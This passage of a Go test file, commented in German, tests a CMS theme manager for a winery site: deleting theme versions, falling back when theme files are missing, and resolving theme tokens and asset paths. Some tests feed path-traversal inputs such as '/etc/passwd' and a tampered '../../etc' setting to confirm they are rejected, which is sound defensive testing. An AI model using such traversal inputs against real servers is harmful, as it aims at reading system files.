	e.form("/admin/themes/builtin")                                    // aktiv –, vorher 1.0.0
	if w := e.form("/admin/themes/delete", "theme", "weingut-klassik@1.1.0"); w.Code != http.StatusSeeOther {
		t.Fatalf("Löschen: %d %s", w.Code, w.Body)
	}
	if _, err := os.Stat(filepath.Join(e.dir, "weingut-klassik", "1.1.0")); !os.IsNotExist(err) {
		t.Errorf("Ordner nicht gelöscht: %v", err)
	}
	if w := e.get("/theme/weingut-klassik/1.1.0/css/theme.css"); w.Code != 404 {
		t.Errorf("gelöschte Version ausgeliefert: %d", w.Code)
	}
}

// Fehlen die Dateien des aktiven Themes (z. B. von Hand gelöscht), bleibt die
// Website mit dem eingebauten Layout erreichbar.
func TestBrokenActiveThemeFallsBack(t *testing.T) {
	e := newEnv(t)
	if w := e.upload(version(t, "1.0.0", nil)); w.Code != http.StatusCreated {
		t.Fatalf("Upload: %d %s", w.Code, w.Body)
	}
	e.form("/admin/themes/activate", "theme", "weingut-klassik@1.0.0")
	if err := os.RemoveAll(filepath.Join(e.dir, "weingut-klassik", "1.0.0", "templates")); err != nil {
		t.Fatal(err)
	}
	// Neuer Prozess (CGI): nichts im Speicher.
	public, _ := core.NewPublic(e.set, []core.Module{e.m, page{}})
	mux := http.NewServeMux()
	public.Mount(mux)
	w := httptest.NewRecorder()
	mux.ServeHTTP(w, httptest.NewRequest("GET", "/kontakt", nil))
	if w.Code != 200 || !strings.Contains(w.Body.String(), "Hallo") || strings.Contains(w.Body.String(), "weingut-klassik") {
		t.Errorf("Rückfall: %d\n%s", w.Code, w.Body)
	}
}

func TestActiveThemeTokens(t *testing.T) {
	e := newEnv(t)
	if at, ok, err := e.m.ActiveTheme(context.Background()); ok || err != nil {
		t.Fatalf("ohne Aktivierung: %v %v %v", at, ok, err)
	}
	e.upload(version(t, "1.0.0", nil))
	e.form("/admin/themes/activate", "theme", "weingut-klassik@1.0.0")
	at, ok, err := e.m.ActiveTheme(context.Background())
	if !ok || err != nil || at.ID != "weingut-klassik" || at.Tokens == nil {
		t.Fatalf("%+v %v %v", at, ok, err)
	}
	if at.Tokens.Colors["primary"] != "#5b1a2e" || at.Tokens.FontHeading != "'Cormorant', Georgia, serif" || at.Tokens.Container != "72rem" {
		t.Errorf("Tokens: %+v", at.Tokens)
	}
	if u, err := at.Asset("css/theme.css"); err != nil || u != "/theme/weingut-klassik/1.0.0/css/theme.css" {
		t.Errorf("Asset: %q %v", u, err)
	}
	for _, bad := range []string{"../theme.json", "css/fehlt.css", "/etc/passwd", "css"} {
		if _, err := at.Asset(bad); err == nil {
			t.Errorf("Asset %q ohne Fehler", bad)
		}
	}
	// Manipulierter Settings-Wert → kein Theme, kein Fehler nach außen.
	e.set.Set(context.Background(), keyActive, "../../etc@1.0.0")
	if _, ok, _ := e.m.ActiveTheme(context.Background()); ok {
		t.Error("ungültiger Wert akzeptiert")
	}
}
